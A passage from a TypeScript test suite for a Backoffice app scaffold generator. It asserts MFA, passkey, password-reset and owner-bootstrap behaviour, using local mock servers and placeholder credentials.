    assert.match(sessionServer, /resolveBackofficeWorkspaceRoot/)
    assert.match(bootstrapScriptSource, /join\(ROOT, 'apps', 'backoffice', '\.env'\)/)
    assert.match(bootstrapScriptSource, /join\(ROOT, '\.env\.local'\)/)
    assert.match(bootstrapScriptSource, /assertStaffStoreExcludedFromDockerContext/)
    assert.match(bootstrapScriptSource, /Cannot run file-backed Backoffice owner bootstrap while UPSTASH_REDIS_REST_URL/)
    assert.match(bootstrapScriptSource, /\.commit\.json/)
    assert.match(bootstrapScriptSource, /canRollbackSafely/)
    assert.match(bootstrapScriptSource, /restoreAtomic0600/)
    const { buildBackendDockerignoreContent } = await import('../src/backend-preset.ts')
    const backendDockerignore = buildBackendDockerignoreContent()
    assert.match(backendDockerignore, /^\*\*\/\*\.pending-owner\.json$/m)
    assert.match(backendDockerignore, /^\*\*\/\.eggy-backoffice-staff\.json\.\*$/m)
    const { buildVerifySecurityScriptMjs } = await import('../src/blueprints/autopilot-and-tests.ts')
    const verifySecScript = buildVerifySecurityScriptMjs('acme-app')
    assert.match(verifySecScript, /FORBIDDEN_TRACKED_RUNTIME_STORE_RE/)
    assert.match(verifySecScript, /collectConfiguredStaffStorePaths/)
    assert.match(verifySecScript, /git ls-files failed; tracked-file checks could not run\./)
    assert.match(verifySecScript, /eggy-backoffice-staff/)

    // Active live-PID lock even older than 30s must NOT be broken by bootstrap (prevents overwriting a paused live writer)
    const lockFilePath = `${storePath}.lock`
    writeFileSync(lockFilePath, `${process.pid}:${Date.now() - 120_000}:live_owner`, 'utf8')
    assert.throws(
      () => {
        execFileSync(process.execPath, [scriptPath, '--email', 'analyst@acme.example'], {
          cwd: bootDir,
          encoding: 'utf8',
          stdio: 'pipe',
        })
      },
      /Timed out waiting for exclusive lock/
    )
    assert.equal(existsSync(lockFilePath), true, 'live-PID lock must remain untouched')
    rmSync(lockFilePath, { force: true })

    // Generated IDs never collide with an existing bo_staff_1 entry
    writeFileSync(
      storePath,
      JSON.stringify([
        { id: 'bo_staff_1', email: 'first@acme.example', role: 'support', passwordHash: 'scrypt$16384$8$1$00$00' },
        { email: 'second@acme.example', role: 'support', passwordHash: 'scrypt$16384$8$1$11$11' },
      ]),
      'utf8'
    )
    execFileSync(process.execPath, [scriptPath, '--email', 'owner@acme.example'], {
      cwd: bootDir,
      encoding: 'utf8',
    })
    const noCollision = JSON.parse(readFileSync(storePath, 'utf8')) as {
      staff: Array<{ id: string; email: string }>
    }
    const ids = noCollision.staff.map((s) => s.id)
    assert.equal(new Set(ids).size, noCollision.staff.length)
    assert.ok(ids.includes('bo_staff_1'))
    assert.ok(ids.includes('bo_staff_2'))

    // Scaffold MFA verification must bind pending challenge cookie, enforce lockout, consume recovery codes atomically, and verify phone OTP delivery
    assert.match(sessionServer, /STAFF_MFA_ATTEMPT_LUA/)
    assert.match(sessionServer, /consume_recovery_code/)
    assert.match(sessionServer, /ERR_RECOVERY_CODE_INVALID/)
    assert.match(sessionServer, /deliverBackofficePhoneOtp/)
    assert.match(sessionServer, /isStaffMfaAccountLocked/)
    assert.match(sessionServer, /verifyAndCompleteStaffMfaChallenge/)
    assert.match(
      sessionServer,
      /export function createStaffSessionId\(staffId: string, options\?: \{ mfaVerified\?: boolean \}\): string/
    )
    assert.match(sessionServer, /authGuard\?: StaffAuthGuard/)
    assert.match(sessionServer, /status: 'auth_stale'/)
    assert.match(authRoute, /setBackofficeMfaChallengeCookie\(res, staff\)/)
    assert.match(authRoute, /verifyAndCompleteStaffMfaChallenge\(rawChallenge, code\)/)
    assert.match(authRoute, /verification\.status === 'locked'/)
    assert.match(authRoute, /deliverBackofficePhoneOtp\(pendingStaff, channel, code\)/)
    assert.match(authRoute, /revalidateVerifiedStaffSessionId\(sid, verification\.staffId\)/)
    assert.equal(authRoute.includes('createStaffSessionId(verification.staffId'), false)
    assert.equal(authRoute.includes('createStaffSessionId(verifiedStaff.id'), false)
    assert.match(authRoute, /confirmBackofficePhoneEnrollment\(rawEnroll, targetStaff\.id, code, \{/)
    assert.match(authRoute, /result\.status === 'auth_stale'/)

    // Unreadable/corrupted staff store aborts without overwriting existing file
    writeFileSync(storePath, '{corrupted', 'utf8')
    assert.throws(() => {
      execFileSync(process.execPath, [scriptPath, '--email', 'owner@acme.example'], {
        cwd: bootDir,
        encoding: 'utf8',
        stdio: 'pipe',
      })
    })
    assert.equal(readFileSync(storePath, 'utf8'), '{corrupted')
  } finally {
    rmSync(bootDir, { recursive: true, force: true })
  }
})

test('buildCodeRabbitYamlContent and core .coderabbit.yaml use quiet major-blocking v2 auto-approvals without deprecated keys', () => {
  const proYaml = buildCodeRabbitYamlContent({
    reviewer: { provider: 'coderabbit', plan: 'free', reviewDrafts: false },
    mainBranch: 'main',
    devBranch: 'dev',
    releaseBranch: 'release/v*',
    hotfixBranch: 'hotfix/v*',
    isPublic: true,
  })
  assert.match(proYaml, /profile:\s*"quiet"/)
  assert.match(proYaml, /auto_approvals:\n\s+enabled:\s*true\n\s+min_blocking_severity:\s*"major"\n\s+approve_on_skipped_review:\s*false/)
  assert.match(proYaml, /collapse_walkthrough:\s*true/)
  assert.match(proYaml, /abort_on_close:\s*true/)
  assert.match(proYaml, /\^release\/v\.\+\$/)
  assert.match(proYaml, /\^hotfix\/v\.\+\$/)
  assert.match(proYaml, /dotenvLint:\n\s+enabled:\s*false/)
  assert.match(proYaml, /languagetool:\n\s+enabled:\s*false/)
  assert.match(proYaml, /learnings:\n\s+scope:\s*"global"/)
  assert.doesNotMatch(proYaml, /request_changes_workflow/)

  const privateFreeYaml = buildCodeRabbitYamlContent({
    reviewer: { provider: 'coderabbit', plan: 'free', reviewDrafts: false },
    mainBranch: 'main',
    devBranch: 'dev',
    isPublic: false,
  })
  assert.match(privateFreeYaml, /auto_approvals:\n\s+enabled:\s*false/)
  assert.doesNotMatch(privateFreeYaml, /min_blocking_severity/)

  const repoCrYaml = readFileSync(join(process.cwd(), '.coderabbit.yaml'), 'utf8')
  assert.match(repoCrYaml, /profile:\s*"quiet"/)
  assert.match(repoCrYaml, /min_blocking_severity:\s*"major"/)
  assert.match(repoCrYaml, /\^release\/v\.\+\$/)
  assert.match(repoCrYaml, /\^hotfix\/v\.\+\$/)
  assert.doesNotMatch(repoCrYaml, /request_changes_workflow/)
  assert.doesNotMatch(repoCrYaml, /eggysh\/platform/)
})

test('backoffice-scaffold documents explicit BACKOFFICE_TAILSCALE_ALLOW_CGNAT_ASN=1 opt-in and supports --allow-cgnat-asn', async () => {
  const boScaffoldMod = await import('../src/blueprints/backoffice-scaffold.ts')
  const provSrc = boScaffoldMod.buildBackofficeProvisionScriptMjs({
    brandName: 'Acme',
    repoName: 'acme-app',
    backofficeOrigin: 'https://backoffice.acme.example',
  })
  const blueprintMd = boScaffoldMod.buildBackofficeBlueprintMarkdown({
    brandName: 'Acme',
    repoName: 'acme-app',
    presetCode: 'b44FiwNyC',
    defaultTheme: 'dark',
    backofficeOrigin: 'https://backoffice.acme.example',
  })
  assert.match(provSrc, /--allow-cgnat-asn/)
  assert.match(provSrc, /--disallow-cgnat-asn/)
  assert.match(provSrc, /BACKOFFICE_TAILSCALE_STRICT_EXACT_IP/)
  assert.match(provSrc, /vercelEnvToSync/)
  assert.match(blueprintMd, /BACKOFFICE_TAILSCALE_ALLOW_CGNAT_ASN=1/)
  assert.match(blueprintMd, /--allow-cgnat-asn/)

  const scaffoldFiles = boScaffoldMod.buildRunnableBackofficeAppFiles({
    brandName: 'Acme',
    repoName: 'acme-app',
    description: 'Acme Backoffice',
    defaultTheme: 'dark',
    backofficeOrigin: 'https://backoffice.acme.example',
    prodOrigin: 'https://acme.example',
    shadcn: createDefaultShadcnConfiguration(),
  })
  const sessionServer = scaffoldFiles.find(([p]) => p === 'apps/backoffice/lib/backoffice-session-server.ts')?.[1] || ''
  const authRoute = scaffoldFiles.find(([p]) => p === 'apps/backoffice/app/api/auth/[action]/route.ts')?.[1] || ''
  const googleCallback = scaffoldFiles.find(([p]) => p === 'apps/backoffice/app/api/auth/callback/google/route.ts')?.[1] || ''
  const securityTab = scaffoldFiles.find(([p]) => p === 'apps/backoffice/components/views/security-tab.tsx')?.[1] || ''
  assert.match(sessionServer, /export function deriveStaffTotpBase32Secret/)
  assert.match(sessionServer, /verifyTotpCode\(\{\s*secret:\s*deriveStaffTotpBase32Secret\(liveAccount\.totpSecretHex\)/)
  assert.doesNotMatch(sessionServer, /verifyTotpCode\(liveAccount\.totpSecretHex,/)
  assert.match(sessionServer, /TWILIO_FROM_NUMBER/)
  assert.doesNotMatch(sessionServer, /TELEGRAM_STAFF_CHAT_ID/)
  assert.match(sessionServer, /STAFF_OTP_SEND_LUA/)
  assert.match(sessionServer, /STAFF_MFA_CONSUME_CHALLENGE_LUA/)
  assert.match(sessionServer, /OK_IDEMPOTENT/)
  assert.match(sessionServer, /bo:staff:mfa_rc_chal:/)
  assert.match(sessionServer, /parsePendingMfaChallengePayload\(rawCookie/)
  assert.match(sessionServer, /patchMode == 'replace_totp'/)
  assert.match(sessionServer, /elseif op == 'append_passkey' then/)
  assert.match(sessionServer, /elseif op == 'update_passkey_sign_count' then/)
  assert.match(sessionServer, /elseif op == 'enroll_phone_channel' then/)
  assert.match(sessionServer, /elseif op == 'remove_phone_channel' then/)
  assert.match(sessionServer, /elseif op == 'reset_password' then/)
  assert.match(sessionServer, /patchMode == 'replace_password'/)
  assert.match(sessionServer, /patchMode == 'replace_role'/)
  assert.match(sessionServer, /WHATSAPP_PHONE_NUMBER_ID/)
  assert.match(sessionServer, /export async function sendBackofficePhoneEnrollmentOtp/)
  assert.match(sessionServer, /export async function confirmBackofficePhoneEnrollment/)
  assert.match(sessionServer, /export async function removeBackofficePhoneChannel/)
  assert.match(sessionServer, /export async function verifyBackofficePasswordResetToken/)
  assert.match(sessionServer, /op == 'reserve'/)
  assert.match(sessionServer, /op === 'release'/)
  assert.match(authRoute, /action === 'enable-totp'/)
  assert.match(authRoute, /action === 'enroll-phone-send'/)
  assert.match(authRoute, /action === 'enroll-phone-verify'/)
  assert.match(authRoute, /action === 'unenroll-phone-channel'/)
  assert.match(authRoute, /createBackofficePasswordResetToken/)
  assert.match(authRoute, /resetStaffPasswordWithToken\(body\.token, password\)/)
  assert.match(sessionServer, /export async function markBackofficePasswordResetTokenUsed/)
  assert.match(authRoute, /excludeCredentials:\s*listPasskeyAllowCredentials\(viewer\.user\.id\)/)
  assert.match(authRoute, /ERR_MFA_RATE_LIMITED/)
  assert.match(authRoute, /disableStaffTotp\(code, targetStaff,/)
  assert.match(authRoute, /setBackofficeSessionCookie\(res, nextSid\)/)
  assert.match(authRoute, /BACKOFFICE_OAUTH_PKCE_COOKIE/)
  assert.match(googleCallback, /decryptJsonEnvelope/)
  assert.match(googleCallback, /https:\/\/oauth2\.googleapis\.com\/token/)
  assert.match(googleCallback, /https:\/\/openidconnect\.googleapis\.com\/v1\/userinfo/)
  assert.match(googleCallback, /getStaffAccountByEmail/)
  assert.match(googleCallback, /staff\.totpEnabled/)
  assert.match(securityTab, /\/api\/auth\/enable-totp/)
  assert.match(sessionServer, /verifyStaffPasskeyAssertion/)
  assert.match(sessionServer, /verifyCryptoSignature/)
  assert.match(authRoute, /action === 'passkey-options'/)
  assert.match(authRoute, /A verified WebAuthn Passkey assertion is required in production/)

  const uiBlocksTsx = boScaffoldMod.buildBackofficeScaffoldingBlocksTsx({
    brandName: 'Acme',
  })
  assert.doesNotMatch(uiBlocksTsx, /setMfaRequired/)

  const ownerBootSrc = boScaffoldMod.buildBackofficeOwnerBootstrapScriptMjs({
    brandName: 'Acme',
    backofficeOrigin: 'https://backoffice.acme.example',
  })
  assert.match(ownerBootSrc, /preserveOwnerIdentity\s*=/)
  assert.match(ownerBootSrc, /if \(!preserveOwnerIdentity && retiredOwnerIds\.length > 0\)/)
  assert.match(sessionServer, /ERR_CANNOT_REMOVE_LAST_ADMIN/)
  assert.match(sessionServer, /ERR_AUTH_STALE/)
  assert.match(sessionServer, /ERR_MFA_AUTH_STALE/)
  assert.match(sessionServer, /consume_totp_challenge/)
  assert.match(sessionServer, /\/<\(\[\^>\\s\]\+@\[\^>\\s\]\+\)>\//)
  assert.match(sessionServer, /\/google\\\.com\$\|googlemail\\\.com\$\/i/)
  assert.match(sessionServer, /ERR_PASSKEY_AUTH_STALE/)
  assert.match(sessionServer, /ERR_PASSKEY_REQUIRES_PERMANENT_PASSWORD/)
  assert.match(sessionServer, /withExclusiveFileLockSync/)
  assert.match(sessionServer, /writeFileAtomicSync/)
  assert.match(authRoute, /listPasskeyAllowCredentials\(viewer\.user\.id\)/)
  assert.match(securityTab, /\/api\/auth\/enroll-phone-send/)
  assert.match(securityTab, /\/api\/auth\/enroll-phone-verify/)
  assert.match(securityTab, /\/api\/auth\/unenroll-phone-channel/)
  assert.match(securityTab, /Reply STOP to opt out or HELP for help/)

  // Deterministic blueprint compiler guard: parse every emitted .ts/.tsx file with zero TypeScript/TSX syntax errors
  const babel = (await import('@babel/core')) as {
    parseSync: (
      code: string,
      opts: {
        filename: string
        sourceType: 'module'
        babelrc: boolean
        configFile: boolean
        parserOpts: { plugins: string[] }
      }
    ) => unknown
  }
  const filesToParse: Array<[string, string]> = [
    ...scaffoldFiles,
    ['eggy/scaffolding/backoffice-ui-blocks.tsx', uiBlocksTsx],
  ]
  for (const [relPath, content] of filesToParse) {
    if (!relPath.endsWith('.ts') && !relPath.endsWith('.tsx')) continue
    const ast = babel.parseSync(content, {
      filename: relPath,
      sourceType: 'module',
      babelrc: false,
      configFile: false,
      parserOpts: {
        plugins: relPath.endsWith('.tsx') ? ['typescript', 'jsx'] : ['typescript'],
      },
    })
    assert.ok(
      ast !== null && typeof ast === 'object',
      `Generated Backoffice blueprint ${relPath} failed TypeScript/TSX syntax parsing`
    )
  }

  // UI-to-API contract guard: every client fetch('/api/auth/<action>') must have a matching server handler
  const fetchedAuthActions = new Set<string>()
  for (const [relPath, content] of scaffoldFiles) {
    if (!relPath.endsWith('.tsx') && !relPath.endsWith('.ts')) continue
    for (const match of content.matchAll(/fetch\(['"`]\/api\/auth\/([a-z0-9-]+)['"`]/g)) {
      if (match[1]) fetchedAuthActions.add(match[1])
    }
  }
  assert.ok(fetchedAuthActions.size >= 8, 'Expected generated Backoffice UI to wire /api/auth/* routes')
  for (const action of fetchedAuthActions) {
    assert.ok(
      authRoute.includes(`action === '${action}'`),
      `Generated Backoffice UI calls /api/auth/${action} without a matching handler in route.ts`
    )
  }

  // Review 6504146954 concurrency, single-session receipt, password-reset CAS, and CGNAT guards
  const provisionBackoffice =
    scaffoldFiles.find(([rel]) => rel === 'scripts/provision-backoffice.mjs')?.[1] ?? ''

  // 1. Live Redis array Lua ops (passkeys & phone channels) + gated revokedSidsKey loop
  assert.ok(!sessionServer.includes("patchMode == 'replace_passkeys'"))
  assert.ok(!sessionServer.includes("patchMode == 'replace_phone'"))
  assert.ok(
    sessionServer.includes(
      "elseif op == 'upsert_account' and ARGV[5] == 'replace_password' then"
    )
  )

  // 2. Single-session recovery-code receipt + pre-reserve crash recovery
  assert.ok(sessionServer.includes('STAFF_CHECK_RECOVERY_RECEIPT_LUA'))
  assert.ok(sessionServer.includes("return 'OK_IDEMPOTENT:' .. recSid"))
  assert.ok(sessionServer.includes('isRecordedStaffSessionStillValid'))
  const preReserveIdx = sessionServer.indexOf('const existingReceipt = await lookupRecordedRecoveryReceipt(')
  const reserveIdx = sessionServer.indexOf(
    "const reservation = await runMfaAttemptOp('reserve', liveAccount.id, pending.challengeId)"
  )
  assert.ok(preReserveIdx > 0 && reserveIdx > preReserveIdx, 'Recovery receipt must be checked before reserve')
  assert.ok(
    authRoute.includes('revalidateVerifiedStaffSessionId(sid, verification.staffId)') &&
      authRoute.includes('revalidateVerifiedStaffSessionId(sid, verifiedStaff.id)')
  )

  // 3. excludeCredentials declared on SecurityTab optData type
  assert.ok(securityTab.includes("excludeCredentials?: Array<{ id: string; type?: 'public-key' }>"))

  // 4. Atomic password-reset CAS + single-use token marker
  assert.ok(sessionServer.includes('export async function resetStaffPasswordWithToken('))
  assert.ok(sessionServer.includes('ERR_RESET_TOKEN_USED'))
  assert.ok(sessionServer.includes('ERR_RESET_TOKEN_STALE'))

  // 5. Separate password-reset send throttle keys (isolated from phone MFA budget)
  assert.ok(sessionServer.includes('bo:staff:pwreset_cd:'))
  assert.ok(sessionServer.includes('bo:staff:pwreset_budget:'))
  assert.ok(!sessionServer.includes("return reservePhoneOtpSendSlot(staffId, 'sms')"))

  // 6. Login phone OTP bound to active phoneE164 + delivering channel & atomically verified in Redis
  assert.ok(
    sessionServer.includes(
      'computePhoneOtpChallengeTag(account.id, `${otpChannel}:${activePhone}:${otpCode}`)'
    )
  )
  assert.ok(
    sessionServer.includes(
      'computePhoneOtpChallengeTag(liveAccount.id, `${pending.otpChannel}:${activePhone}:${cleanCode}`)'
    )
  )
  assert.ok(sessionServer.includes("elseif op == 'consume_phone_otp_challenge' then"))

  // 7. CGNAT explicit process env '0'/'1' pass-through + scoped local file '0' withdrawal + legacy alias compatibility + strictExactIp '1' forwarding (never template default '0')
  assert.ok(provisionBackoffice.includes("explicitProcessCgnat === '0' || explicitProcessCgnat === '1'"))
  assert.ok(provisionBackoffice.includes("prodAllowCgnat === '0' || prodAllowCgnat === '1'"))
  assert.ok(provisionBackoffice.includes("prodStrictExactIp === '0' || prodStrictExactIp === '1'"))
  assert.ok(
    provisionBackoffice.includes(
      "'BACKOFFICE_TAILSCALE_ALLOW_CGNAT_ASN',\n    'EGGY_BACKOFFICE_TAILSCALE_ALLOW_CGNAT_ASN'"
    )
  )

  // 8. Review 6505802564 atomic owner reset, passkey session CAS, permanent-password fallback, cross-process file lock, & persisted local receipts
  assert.ok(ownerBootSrc.includes('const replacedOwnerId ='))
  assert.ok(ownerBootSrc.includes('renameSync(webauthnTmpPath, webauthnPath)'))
  assert.ok(!ownerBootSrc.includes('// Ignore malformed sidecar webauthn file during owner reset'))
  assert.ok(sessionServer.includes("'bo:staff:webauthn_passkeys'"))
  assert.ok(sessionServer.includes('WEBAUTHN_STORE_PATH'))
  assert.ok(sessionServer.includes('withExclusiveFileLockSync'))
  assert.ok(sessionServer.includes('writeFileAtomicSync'))
  assert.ok(sessionServer.includes('consumedRecoveryReceipts: Object.fromEntries('))
  assert.ok(sessionServer.includes('consumedMfaChallenges: Object.fromEntries('))
  assert.ok(sessionServer.includes('ERR_PASSKEY_AUTH_STALE'))
  assert.ok(sessionServer.includes('ERR_PASSKEY_REQUIRES_PERMANENT_PASSWORD'))
  assert.ok(!sessionServer.includes('bo:staff:mfa_rc_unack:'))
  assert.ok(!sessionServer.includes('acknowledgeStaffRecoveryReceipt'))
  assert.ok(sessionServer.includes('ERR_ENROLL_AUTH_STALE'))
  assert.ok(sessionServer.includes('MFA_RECOVERY_RECEIPT_TTL_SEC'))
  assert.ok(sessionServer.includes('local function releaseMfaAttemptKeys('))
  assert.ok(sessionServer.includes('local consumedKey = KEYS[6]'))
  assert.ok(sessionServer.includes('(revokedStaffBeforeMs.get(account.id) ?? 0) + 1'))
  assert.ok(authRoute.includes('checkPendingMfaChallengeAvailable(pendingStaff.id, pending.challengeId)'))
  assert.ok(authRoute.includes('invalidatePendingMfaChallenge(pendingMfa.challengeId)'))
  assert.ok(
    authRoute.includes('const allowCredentials = pendingMfa ? listPasskeyAllowCredentials(pendingMfa.staffId) : []')
  )
  assert.ok(securityTab.includes("residentKey: 'required'"))
  assert.ok(securityTab.includes('requireResidentKey: true'))
  assert.ok(sessionServer.includes('existingIssuedAtMs?: number'))
  assert.ok(sessionServer.includes("return 'MISMATCH'"))
  assert.ok(authRoute.includes('pending.issuedAtMs'))

  const secretPolicy = await import('../src/blueprints/secret-env-policy.ts')
  assert.equal(secretPolicy.PUBLIC_PLAIN_ENV_KEYS.has('BACKOFFICE_TAILSCALE_STRICT_EXACT_IP'), true)
  assert.equal(secretPolicy.PUBLIC_PLAIN_ENV_KEYS.has('EGGY_BACKOFFICE_TAILSCALE_STRICT_EXACT_IP'), true)
})

test('createGitopsGitHubClient findCommentWithMarker supports authorLogin, excludeAuthorLogins, and bodyMustInclude', async () => {
  const { createServer } = await import('node:http')
  const server = createServer((req, res) => {
    if (req.url?.includes('/issues/42/comments')) {
      res.writeHead(200, { 'Content-Type': 'application/json' })
      res.end(
        JSON.stringify([
          {
            id: 101,
            user: { type: 'Bot', login: 'other-bot[bot]' },
            body: '<!-- eggy-app:review:abc123 -->\n@coderabbitai review',
          },
          {
            id: 102,
            user: { type: 'Bot', login: 'eggysh[bot]' },
            body: '<!-- eggy-app:review:abc123 -->\nstatus note without command',
          },
          {
            id: 103,
            user: { type: 'Bot', login: 'eggysh[bot]' },
            body: '<!-- eggy-app:review:abc123 -->\n@coderabbitai review',
          },
        ])
      )
      return
    }
    res.writeHead(404)
    res.end('{}')
  })
  await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', resolve))
  const addr = server.address() as { port: number }
  try {
    const gh = createGitopsGitHubClient({
      token: 'ghs_fixture_token',
      repository: 'eggysh/demo',
      apiUrl: `http://127.0.0.1:${addr.port}`,
    })
    const strictHit = await gh.findCommentWithMarker(42, '<!-- eggy-app:review:abc123 -->', {
      authorLogin: 'eggysh[bot]',
      bodyMustInclude: '@coderabbitai review',
    })
    assert.equal(strictHit?.id, 103)

    const excludedHit = await gh.findCommentWithMarker(42, '<!-- eggy-app:review:abc123 -->', {
      excludeAuthorLogins: ['other-bot[bot]'],
      bodyMustInclude: '@coderabbitai review',
    })
    assert.equal(excludedHit?.id, 103)

    const tokenHit = await gh.findCommentWithMarker(42, '<!-- eggy-app:review:abc123 -->', {
      authorLoginMustInclude: 'eggy[bot]',
      bodyMustInclude: '@coderabbitai review',
    })
    assert.equal(tokenHit?.id, 103)

    const missAuthor = await gh.findCommentWithMarker(42, '<!-- eggy-app:review:abc123 -->', {
      authorLogin: 'different-app[bot]',
      bodyMustInclude: '@coderabbitai review',
    })
    assert.equal(missAuthor, null)
  } finally {
    await new Promise<void>((resolve) => server.close(() => resolve()))
  }
})

test('bootstrap-backoffice-owner.mjs enforces store alignment with Upstash across local and production modes, retires auth factors on --production --reset, omits local store creds on --no-bootstrap-owner, and recovers commit markers', async () => {
  const { execFile } = await import('node:child_process')
  const { createHash, generateKeyPairSync, sign: cryptoSign } = await import('node:crypto')
  const { createServer } = await import('node:http')
  const { pathToFileURL } = await import('node:url')
  const { promisify } = await import('node:util')
  const execFileAsync = promisify(execFile)
  const boScaffoldMod = await import('../src/blueprints/backoffice-scaffold.ts')
  const bootDir = mkdtempSync(join(tmpdir(), 'eggy-bo-local-align-'))
  const scriptsDir = join(bootDir, 'scripts')
  mkdirSync(scriptsDir, { recursive: true })
  const scriptPath = join(scriptsDir, 'bootstrap-backoffice-owner.mjs')
  const provScriptPath = join(scriptsDir, 'provision-backoffice.mjs')
  const storePath = join(bootDir, '.eggy-backoffice-staff.json')
  const webauthnPath = `${storePath}.webauthn.json`
  const commitMarkerPath = `${storePath}.commit.json`
  const ownerEnvPath = join(bootDir, '.env.backoffice-owner.local')
  writeFileSync(
    scriptPath,
    boScaffoldMod.buildBackofficeOwnerBootstrapScriptMjs({
      brandName: 'Acme',
      backofficeOrigin: 'https://backoffice.acme.example',
    }),
    'utf8'
  )
  writeFileSync(
    provScriptPath,
    boScaffoldMod.buildBackofficeProvisionScriptMjs({
      brandName: 'Acme',
      repoName: 'acme-app',
      backofficeOrigin: 'https://backoffice.acme.example',
    }),
    'utf8'
  )

  let redisRequestCount = 0
  let upstashPipelineResponse: Array<{ result: unknown }> = [
    { result: [] },
    { result: [] },
    { result: [] },
    { result: null },
    { result: [] },
  ]
  const server = createServer((req, res) => {
    redisRequestCount += 1
    res.writeHead(200, { 'Content-Type': 'application/json' })
    if (req.url === '/pipeline') {
      res.end(JSON.stringify(upstashPipelineResponse))
      return
    }
    res.end(JSON.stringify({ result: 'OK' }))
  })
  await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', resolve))
  const addr = server.address() as { port: number }
  const upstashUrl = `http://127.0.0.1:${addr.port}`

  try {
    // 1. Local AND --reset invocations MUST reject when active Upstash credentials are configured (zero Redis requests, zero local file mutations)
    for (const [cmdScript, cmdArgs, extraEnv] of [
      [scriptPath, ['--email', 'owner@acme.example'], {}],
      [scriptPath, ['--production', '--email', 'owner@acme.example', '--reset'], {}],
      [provScriptPath, ['--no-vercel', '--email', 'owner@acme.example'], {}],
      [
        provScriptPath,
        ['--vercel', '--reset-owner', '--email', 'owner@acme.example'],
        { VERCEL_TOKEN: 'vtok_test_reject' },
      ],
    ] as Array<[string, string[], Record<string, string>]>) {
      await assert.rejects(
        () =>
          execFileAsync(process.execPath, [cmdScript, ...cmdArgs], {
            cwd: bootDir,
            encoding: 'utf8',
            env: {
              ...process.env,
              UPSTASH_REDIS_REST_URL: upstashUrl,
              UPSTASH_REDIS_REST_TOKEN: 'tok_test',
              RESEND_API_KEY: '',
              ...extraEnv,
            },
          }),
        /Cannot run file-backed Backoffice owner bootstrap while UPSTASH_REDIS_REST_URL/
      )
    }
    assert.equal(redisRequestCount, 0, 'rejected bootstrap invocations must never contact Upstash Redis')
    assert.equal(existsSync(storePath), false, 'rejected bootstrap must not write local staff store')
    assert.equal(existsSync(ownerEnvPath), false, 'rejected bootstrap must not write owner env')

    // 1b. Production bootstrap WITHOUT --reset succeeds in Redis-aware mode when Upstash is empty (atomically seeds Upstash via EVAL + writes one-time .env.backoffice-owner.local), and when populated verifies matching owner WITHOUT writing or exporting Redis secrets
    const upstashProdOut = await execFileAsync(
      process.execPath,
      [scriptPath, '--production', '--email', 'owner@acme.example'],
      {
        cwd: bootDir,
        encoding: 'utf8',
        env: {
          ...process.env,
          UPSTASH_REDIS_REST_URL: upstashUrl,
          UPSTASH_REDIS_REST_TOKEN: 'tok_test',
          RESEND_API_KEY: '',
        },
      }
    )
    const upstashProdSummary = JSON.parse(upstashProdOut.stdout.trim().split(/\r?\n/).pop() || '{}') as {
      ok?: boolean
      mode?: string
      isolatedStore?: string
    }
    assert.equal(upstashProdSummary.ok, true)
    assert.equal(upstashProdSummary.mode, 'production-upstash')
    assert.equal(upstashProdSummary.isolatedStore, 'upstash-redis')
    assert.equal(existsSync(storePath), false, 'Redis-aware production bootstrap must not create unused local staff store')
    assert.equal(existsSync(ownerEnvPath), true, 'empty-Upstash production bootstrap must write one-time .env.backoffice-owner.local')
    rmSync(ownerEnvPath, { force: true })

    upstashPipelineResponse = [
      {
        result: [
          'bo_owner_01',
          JSON.stringify({
            id: 'bo_owner_01',
            email: 'owner@acme.example',
            role: 'superadmin',
            passwordHash: 'scrypt$16384$8$1$aa$bb',
            totpEnabled: true,
            totpSecretHex: 'a'.repeat(40),
          }),
        ],
      },
      { result: [] },
      { result: [] },
      { result: null },
      { result: [] },
    ]
    const upstashReuseOut = await execFileAsync(
      process.execPath,
      [scriptPath, '--production', '--email', 'owner@acme.example'],
      {
        cwd: bootDir,
        encoding: 'utf8',
        env: {
          ...process.env,
          UPSTASH_REDIS_REST_URL: upstashUrl,
          UPSTASH_REDIS_REST_TOKEN: 'tok_test',
          RESEND_API_KEY: '',
        },
      }
    )
    const upstashReuseSummary = JSON.parse(upstashReuseOut.stdout.trim().split(/\r?\n/).pop() || '{}') as {
      ok?: boolean
      reusedExistingUpstashOwner?: boolean
    }
    assert.equal(upstashReuseSummary.ok, true)
    assert.equal(upstashReuseSummary.reusedExistingUpstashOwner, true)
    assert.equal(
      existsSync(ownerEnvPath),
      false,
      'populated-Upstash reuse must NOT copy live Redis credentials into local .env.backoffice-owner.local'
    )
    assert.equal(existsSync(storePath), false)

    upstashPipelineResponse = [
      {
        result: [
          'bo_owner_01',
          JSON.stringify({
            id: 'bo_owner_01',
            email: 'existing-owner@acme.example',
            role: 'superadmin',
            passwordHash: 'scrypt$16384$8$1$aa$bb',
          }),
        ],
      },
      { result: [] },
      { result: [] },
      { result: null },
      { result: [] },
    ]
    await assert.rejects(
      () =>
        execFileAsync(process.execPath, [scriptPath, '--production', '--email', 'owner@acme.example'], {
          cwd: bootDir,
          encoding: 'utf8',
          env: {
            ...process.env,
            UPSTASH_REDIS_REST_URL: upstashUrl,
            UPSTASH_REDIS_REST_TOKEN: 'tok_test',
            RESEND_API_KEY: '',
          },
        }),
      /Cannot replace Backoffice owner while Upstash Redis is already populated/
    )

    // 2. File-backed --production setup (without Upstash) succeeds and --production --reset retires prior owner password & P-256 passkey in the runtime
    await execFileAsync(process.execPath, [scriptPath, '--production', '--email', 'owner@acme.example'], {
      cwd: bootDir,
      encoding: 'utf8',
      env: {
        ...process.env,
        UPSTASH_REDIS_REST_URL: '',
        UPSTASH_REDIS_REST_TOKEN: '',
        RESEND_API_KEY: '',
      },
    })
    assert.equal(existsSync(storePath), true)
    assert.equal(existsSync(ownerEnvPath), true)
    const initialOwnerEnv = readFileSync(ownerEnvPath, 'utf8')
    const tempPassword1 = /^BACKOFFICE_OWNER_TEMP_PASSWORD=(.+)$/m.exec(initialOwnerEnv)?.[1]?.trim() || ''
    assert.ok(tempPassword1.length >= 24)
    const initialSnap = JSON.parse(readFileSync(storePath, 'utf8')) as {
      staff: Array<{ id: string; totpSecretHex: string }>
    }
    const initialOwnerId = initialSnap.staff[0]!.id
    const initialTotp = initialSnap.staff[0]!.totpSecretHex
    assert.equal(initialOwnerId, 'bo_owner_01')

    const { publicKey, privateKey } = generateKeyPairSync('ec', { namedCurve: 'prime256v1' })
    const spkiB64Url = publicKey.export({ format: 'der', type: 'spki' }).toString('base64url')
    writeFileSync(
      webauthnPath,
      JSON.stringify({
        bo_owner_01: [
          {
            id: 'cred_prod_old',
            credentialId: 'cred_prod_old',
